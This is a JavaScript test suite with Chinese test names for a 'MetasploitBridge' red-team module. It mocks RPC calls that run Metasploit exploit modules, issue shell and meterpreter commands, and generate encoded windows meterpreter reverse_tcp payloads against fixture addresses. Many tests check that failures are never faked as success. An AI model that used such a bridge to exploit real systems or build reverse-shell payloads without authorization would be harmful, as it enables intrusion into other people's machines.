import test from 'node:test'
import assert from 'node:assert/strict'

import { MetasploitBridge } from '../lib/redteam/metasploit-bridge.js'

function jsonResponse(payload, { status = 200, raw } = {}) {
  return {
    ok: status >= 200 && status < 300,
    status,
    text: async () => raw === undefined ? JSON.stringify(payload) : raw,
  }
}

function rpcResult(result, options = {}) {
  return jsonResponse({ jsonrpc: '2.0', id: 1, result }, options)
}

function createMockFetch(handler) {
  const calls = []
  const fetch = async (url, init) => {
    const request = {
      url,
      method: init.method,
      headers: init.headers,
      signal: init.signal,
      body: JSON.parse(init.body),
    }
    calls.push(request)
    return handler(request, calls.length)
  }
  return { calls, fetch }
}

function createRpcBridge(handler, options = {}) {
  const mock = createMockFetch(handler)
  const bridge = new MetasploitBridge({
    mode: 'rpc',
    rpcUrl: 'https://rpc.fixture:55552/api/1.0',
    rpcUsername: 'rpc-user',
    rpcPassword: 'rpc-password',
    rpcTimeout: 100,
    fetch: mock.fetch,
    ...options,
  })
  return { bridge, calls: mock.calls }
}

function assertAbortOrTimeout(name, code) {
  return error => {
    assert.equal(error.name, name)
    assert.equal(error.code, code)
    return true
  }
}

test('RPC connect/login 使用显式 host/port/ssl，后续请求把 token 放在参数首位', async () => {
  const mock = createMockFetch(request => {
    if (request.body.method === 'auth.login') {
      return rpcResult({ result: 'success', token: 'TOKEN-ABC' })
    }
    assert.equal(request.body.method, 'session.list')
    return rpcResult({})
  })
  const bridge = new MetasploitBridge({
    mode: 'rpc',
    rpcHost: 'msf.fixture',
    rpcPort: 55553,
    rpcSsl: true,
    rpcUsername: 'alice',
    rpcPassword: 'p@ss "quoted"',
    fetch: mock.fetch,
  })

  assert.deepEqual(await bridge.connect(), { success: true, token: 'TOKEN-ABC' })
  assert.deepEqual(await bridge.listSessions(), [])
  assert.deepEqual(await bridge.connect(), { success: true, token: 'TOKEN-ABC' })

  assert.equal(mock.calls.length, 2, '已有 token 的 connect 不重复登录')
  assert.equal(mock.calls[0].url, 'https://msf.fixture:55553/api/1.0')
  assert.equal(mock.calls[0].method, 'POST')
  assert.equal(mock.calls[0].headers['content-type'], 'application/json')
  assert.deepEqual(mock.calls[0].body, {
    jsonrpc: '2.0', id: 1, method: 'auth.login', params: ['alice', 'p@ss "quoted"'],
  })
  assert.deepEqual(mock.calls[1].body, {
    jsonrpc: '2.0', id: 2, method: 'session.list', params: ['TOKEN-ABC'],
  })
})

test('rpcUrl 优先且原样使用，认证失败不会保存 token 或伪装连接成功', async () => {
  const { bridge, calls } = createRpcBridge(() => rpcResult({
    result: 'failure', error_message: 'bad credentials',
  }), {
    rpcUrl: 'http://explicit.fixture:8080/custom-rpc',
    rpcHost: 'ignored.fixture',
    rpcPort: 1,
    rpcSsl: true,
  })

  await assert.rejects(bridge.login(), error => {
    assert.equal(error.code, 'MSF_RPC_AUTH_FAILED')
    assert.match(error.message, /bad credentials/)
    return true
  })
  assert.equal(bridge.rpcToken, null)
  assert.equal(calls.length, 1)
  assert.equal(calls[0].url, 'http://explicit.fixture:8080/custom-rpc')
  assert.deepEqual(calls[0].body.params, ['rpc-user', 'rpc-password'])
  assert.equal(calls[0].body.params.includes('undefined'), false)
})

test('module.execute 拆分模块类型/名称，JSON 编码大写 options 且保留值类型', async () => {
  const { bridge, calls } = createRpcBridge(request => {
    if (request.body.method === 'auth.login') return rpcResult({ result: 'success', token: 'T' })
    assert.equal(request.body.method, 'module.execute')
    return rpcResult({ job_id: 17, uuid: 'job-uuid' })
  })

  const options = {
    rhosts: '192.0.2.10',
    rport: 445,
    payload: 'windows/x64/meterpreter/reverse_tcp',
    lhost: '198.51.100.8',
    lport: 4444,
    SSL: true,
    custom_flag: false,
    targeturi: '/a path/?x=1&y="two"',
  }
  const result = await bridge.executeModule('exploit/windows/smb/fixture', options, false)

  assert.equal(result.success, true)
  assert.equal(result.status, 'submitted')
  assert.equal(result.job_id, 17)
  assert.equal(result.session_id, null)
  assert.notEqual(result.session_id, result.job_id)
  assert.deepEqual(result.sessions, [])
  assert.equal(result.proof, null)
  assert.equal(result.output, null, '未返回 output 时不伪造命令或模块输出')
  assert.deepEqual(calls[1].body.params, [
    'T',
    'exploit',
    'windows/smb/fixture',
    {
      RHOSTS: '192.0.2.10',
      RPORT: 445,
      PAYLOAD: 'windows/x64/meterpreter/reverse_tcp',
      LHOST: '198.51.100.8',
      LPORT: 4444,
      SSL: true,
      CUSTOM_FLAG: false,
      TARGETURI: '/a path/?x=1&y="two"',
    },
  ])
})

test('job_id 不是 session；只有 session.list 的真实 map 构成会话证据', async () => {
  const sessionMap = {
    23: {
      type: 'meterpreter',
      tunnel_peer: '192.0.2.20:49152',
      via_exploit: 'exploit/windows/smb/fixture',
      info: 'real RPC metadata',
    },
  }
  const { bridge } = createRpcBridge(request => {
    if (request.body.method === 'auth.login') return rpcResult({ result: 'success', token: 'T' })
    if (request.body.method === 'module.execute') return rpcResult({ job_id: 4, uuid: 'u' })
    if (request.body.method === 'session.list') return rpcResult(sessionMap)
    throw new Error(`unexpected method ${request.body.method}`)
  })

  const execution = await bridge.executeModule('exploit/windows/smb/fixture', { rhosts: '192.0.2.20' }, false)
  assert.equal(execution.job_id, 4)
  assert.equal(execution.session_id, null)
  assert.deepEqual(execution.sessions, [])

  const sessions = await bridge.listSessions()
  assert.equal(sessions.length, 1)
  assert.deepEqual(sessions[0], { ...sessionMap[23], id: '23' })
  assert.notEqual(sessions[0].id, String(execution.job_id))
  assert.equal(bridge.sessions.get('23').tunnel_peer, '192.0.2.20:49152')
  assert.equal(await bridge.hasShell(23), true)
})

test('session.list 空 map 才返回空列表，异常 map 不伪造会话', async () => {
  const empty = createRpcBridge(() => rpcResult({}), { rpcToken: 'T' })
  assert.deepEqual(await empty.bridge.listSessions(), [])

  const malformed = createRpcBridge(() => rpcResult(['not', 'a', 'map']), { rpcToken: 'T' })
  await assert.rejects(malformed.bridge.listSessions(), error => error.code === 'MSF_RPC_INVALID_RESPONSE')

  const malformedEntry = createRpcBridge(() => rpcResult({ 1: null }), { rpcToken: 'T' })
  await assert.rejects(malformedEntry.bridge.listSessions(), error => error.code === 'MSF_RPC_INVALID_RESPONSE')
})

test('shell 会话先 shell_write 再 shell_read，输出逐字来自 read.data', async () => {
  const expectedOutput = 'fixture-user\nsecond line\n'
  const { bridge, calls } = createRpcBridge(request => {
    const { method, params } = request.body
    if (method === 'session.list') return rpcResult({ 4: { type: 'shell', desc: 'Command shell' } })
    if (method === 'session.shell_write') {
      assert.deepEqual(params, ['T', '4', 'whoami\n'])
      return rpcResult({ result: 'success', write_count: 7 })
    }
    if (method === 'session.shell_read') {
      assert.deepEqual(params, ['T', '4'])
      return rpcResult({ result: 'success', data: expectedOutput, read_pointer: 22 })
    }
    throw new Error(`unexpected method ${method}`)
  }, { rpcToken: 'T' })

  assert.equal(await bridge.executeCommand(4, 'whoami'), expectedOutput)
  assert.deepEqual(calls.map(call => call.body.method), [
    'session.list', 'session.shell_write', 'session.shell_read',
  ])
})

test('meterpreter 使用 run_single，并在需要时读取真实 meterpreter buffer', async () => {
  const expectedOutput = 'Server username: FIXTURE\\user\n'
  const { bridge, calls } = createRpcBridge(request => {
    const { method, params } = request.body
    if (method === 'session.list') return rpcResult({ 8: { type: 'meterpreter' } })
    if (method === 'session.meterpreter_run_single') {
      assert.deepEqual(params, ['T', '8', 'getuid'])
      return rpcResult({ result: 'success' })
    }
    if (method === 'session.meterpreter_read') {
      assert.deepEqual(params, ['T', '8'])
      return rpcResult({ result: 'success', data: expectedOutput })
    }
    throw new Error(`unexpected method ${method}`)
  }, { rpcToken: 'T' })

  assert.equal(await bridge.executeCommand('8', 'getuid'), expectedOutput)
  assert.deepEqual(calls.map(call => call.body.method), [
    'session.list', 'session.meterpreter_run_single', 'session.meterpreter_read',
  ])
})

test('meterpreter 直接返回 output 时不额外构造输出或读取', async () => {
  const { bridge, calls } = createRpcBridge(request => {
    if (request.body.method === 'session.list') return rpcResult({ 9: { type: 'meterpreter' } })
    if (request.body.method === 'session.meterpreter_run_single') {
      return rpcResult({ result: 'success', output: 'direct rpc output\n' })
    }
    throw new Error('unexpected extra RPC call')
  }, { rpcToken: 'T' })

  assert.equal(await bridge.executeCommand(9, 'sysinfo'), 'direct rpc output\n')
  assert.equal(calls.length, 2)
})

test('不存在或不支持的会话明确报错，不发送伪命令', async () => {
  const missing = createRpcBridge(() => rpcResult({}), { rpcToken: 'T' })
  await assert.rejects(missing.bridge.executeCommand(99, 'id'), error => {
    assert.equal(error.code, 'MSF_RPC_SESSION_NOT_FOUND')
    return true
  })

  const unsupported = createRpcBridge(() => rpcResult({ 2: { type: 'powershell' } }), { rpcToken: 'T' })
  await assert.rejects(unsupported.bridge.executeCommand(2, 'id'), error => {
    assert.equal(error.code, 'MSF_RPC_UNSUPPORTED_SESSION')
    assert.match(error.message, /powershell/)
    return true
  })
  assert.equal(unsupported.calls.length, 1)
})

test('会话接口 result=failure 被作为异常处理，不返回成功占位符', async () => {
  const { bridge } = createRpcBridge(request => {
    if (request.body.method === 'session.list') return rpcResult({ 4: { type: 'shell' } })
    if (request.body.method === 'session.shell_write') {
      return rpcResult({ result: 'failure', error_message: 'closed channel' })
    }
    throw new Error('read must not follow a failed write')
  }, { rpcToken: 'T' })

  await assert.rejects(bridge.executeCommand(4, 'id'), error => {
    assert.equal(error.code, 'MSF_RPC_OPERATION_FAILED')
    assert.match(error.message, /closed channel/)
    return true
  })
})

test('非 2xx 响应包含 HTTP 状态并拒绝请求', async () => {
  const { bridge } = createRpcBridge(() => jsonResponse({}, {
    status: 503,
    raw: 'upstream unavailable',
  }), { rpcToken: 'T' })

  await assert.rejects(bridge.listSessions(), error => {
    assert.equal(error.code, 'MSF_RPC_HTTP_ERROR')
    assert.equal(error.status, 503)
    assert.match(error.message, /503/)
    assert.match(error.message, /upstream unavailable/)
    return true
  })
})

test('无效 JSON、JSON-RPC error 与缺失 result 均明确失败', async (t) => {
  await t.test('invalid JSON', async () => {
    const { bridge } = createRpcBridge(() => jsonResponse({}, { raw: '<html>not json</html>' }), { rpcToken: 'T' })
    await assert.rejects(bridge.listSessions(), error => error.code === 'MSF_RPC_INVALID_JSON')
  })

  await t.test('JSON-RPC error', async () => {
    const { bridge } = createRpcBridge(() => jsonResponse({
      jsonrpc: '2.0', id: 1, error: { code: -32601, message: 'Method not found' },
    }), { rpcToken: 'T' })
    await assert.rejects(bridge.listSessions(), error => {
      assert.equal(error.code, 'MSF_RPC_ERROR')
      assert.equal(error.rpcCode, -32601)
      assert.match(error.message, /Method not found/)
      return true
    })
  })

  await t.test('missing result', async () => {
    const { bridge } = createRpcBridge(() => jsonResponse({ jsonrpc: '2.0', id: 1 }), { rpcToken: 'T' })
    await assert.rejects(bridge.listSessions(), error => error.code === 'MSF_RPC_INVALID_RESPONSE')
  })
})

test('timeout 会中止 fetch 并保留 TimeoutError 语义', async () => {
  const { bridge, calls } = createRpcBridge(request => new Promise((resolve, reject) => {
    const signal = request.signal
    const rejectAbort = () => reject(signal.reason)
    if (signal.aborted) rejectAbort()
    else signal.addEventListener('abort', rejectAbort, { once: true })
  }), { rpcToken: 'T', rpcTimeout: 15 })

  await assert.rejects(
    bridge.listSessions(),
    assertAbortOrTimeout('TimeoutError', 'MSF_RPC_TIMEOUT')
  )
  assert.equal(calls.length, 1)
  assert.equal(calls[0].signal.aborted, true)
})

test('外部 AbortSignal 会取消请求，预取消信号不会发起 fetch', async () => {
  const pending = createRpcBridge(request => new Promise((resolve, reject) => {
    const signal = request.signal
    const rejectAbort = () => reject(signal.reason)
    if (signal.aborted) rejectAbort()
    else signal.addEventListener('abort', rejectAbort, { once: true })
  }), { rpcToken: 'T', rpcTimeout: 1000 })
  const controller = new AbortController()
  const request = pending.bridge.listSessions({ signal: controller.signal })
  controller.abort()
  await assert.rejects(request, error => error.name === 'AbortError')

  const preaborted = createRpcBridge(() => { throw new Error('fetch must not run') }, { rpcToken: 'T' })
  const cancelled = new AbortController()
  cancelled.abort()
  await assert.rejects(
    preaborted.bridge._rpcRequest('session.list', [], { signal: cancelled.signal }),
    error => error.name === 'AbortError'
  )
  assert.equal(preaborted.calls.length, 0)
})

test('fetch 自身异常原样传播，不转成虚假的空会话或成功输出', async () => {
  const networkError = new Error('fixture socket closed')
  const { bridge } = createRpcBridge(() => { throw networkError }, { rpcToken: 'T' })
  await assert.rejects(bridge.listSessions(), error => error === networkError)
})

test('RPC payload 通过 payload module.execute 生成，并编码真实返回字节', async () => {
  const { bridge, calls } = createRpcBridge(request => {
    assert.equal(request.body.method, 'module.execute')
    return rpcResult({ result: 'success', payload: '\x00ABC' })
  }, { rpcToken: 'T' })

  const result = await bridge.generatePayload('windows/x64/meterpreter/reverse_tcp', {
    lhost: '198.51.100.9',
    lport: 4444,
    format: 'exe',
    architecture: 'x64',
    platform: 'Windows',
    iterations: 2,
    badchars: '\x00\xff',
  })

  assert.equal(result.success, true)
  assert.equal(result.payload, Buffer.from('\x00ABC', 'binary').toString('base64'))
  assert.equal(result.size, 4)
  assert.equal(result.format, 'exe')
  assert.equal(result.encoded, true)
  assert.match(result.handler_cmd, /use exploit\/multi\/handler/)
  assert.deepEqual(calls[0].body.params, [
    'T',
    'payload',
    'windows/x64/meterpreter/reverse_tcp',
    {
      LHOST: '198.51.100.9',
      LPORT: 4444,
      Format: 'exe',
      Encoder: 'x86/shikata_ga_nai',
      Iterations: 2,
      BadChars: '\x00\xff',
      Arch: 'x64',
      Platform: 'Windows',
    },
  ])
})

test('RPC payload 未返回字节时明确 unsupported，不伪造成功', async () => {
  const { bridge } = createRpcBridge(() => rpcResult({ result: 'success', job_id: 3 }), { rpcToken: 'T' })
  const result = await bridge.generatePayload('linux/x64/meterpreter/reverse_tcp', {})
  assert.equal(result.success, false)
  assert.equal(result.unsupported, true)
  assert.equal(result.code, 'MSF_RPC_PAYLOAD_UNSUPPORTED')
  assert.equal('payload' in result, false)
})

test('module.execute 的 result=failure 与非法模块路径均返回失败', async () => {
  const failed = createRpcBridge(() => rpcResult({ result: 'failure', error: 'module failed' }), { rpcToken: 'T' })
  const failure = await failed.bridge.executeModule('exploit/fixture/module', {}, false)
  assert.equal(failure.success, false)
  assert.equal(failure.code, 'MSF_RPC_OPERATION_FAILED')
  assert.match(failure.error, /module failed/)

  const invalid = createRpcBridge(() => { throw new Error('fetch must not run') }, { rpcToken: 'T' })
  const invalidResult = await invalid.bridge.executeModule('not-a-module-path', {}, false)
  assert.equal(invalidResult.success, false)
  assert.equal(invalidResult.code, 'MSF_RPC_INVALID_MODULE')
  assert.equal(invalid.calls.length, 0)
})

test('venom 的显式 dry-run、本地会话与模拟命令行为保持不变且不会调用 fetch', async () => {
  let fetchCalled = false
  const bridge = new MetasploitBridge({
    mode: 'venom',
    fetch: async () => { fetchCalled = true; throw new Error('unexpected fetch') },
  })
  bridge.sessions.set('local', { id: 'local', type: 'meterpreter' })

  assert.deepEqual(await bridge.listSessions(), [{ id: 'local', type: 'meterpreter' }])
  assert.equal(
    await bridge.executeCommand('local', 'id'),
    '[session local] id\n> Command executed (simulated)'
  )
  assert.equal(await bridge.hasShell('local'), true)

  const options = {
    rhosts: '192.0.2.1', payload: 'windows/meterpreter/reverse_tcp', lhost: '198.51.100.1', lport: 4444,
  }
  /* 干运行必须显式请求：编排器默认已改为真实执行（见 README「执行模型」）。 */
  const dryRun = await bridge.executeModule('exploit/fixture/module', options, true)
  assert.equal(dryRun.success, true)
  assert.equal(dryRun.dryRun, true)
  assert.match(dryRun.handler_cmd, /exploit -j$/)

  /* 省略 dryRun 就走真实执行分支；venom 模式没有执行能力，必须明确报不支持而不是假成功。 */
  const implicit = await bridge.executeModule('exploit/fixture/module', options)
  assert.equal(implicit.success, false)
  assert.match(implicit.error, /msfvenom 模式不支持实际执行模块/)

  const actual = await bridge.executeModule('exploit/fixture/module', {}, false)
  assert.equal(actual.success, false)
  assert.match(actual.error, /msfvenom 模式不支持实际执行模块/)
  assert.equal(fetchCalled, false)
})
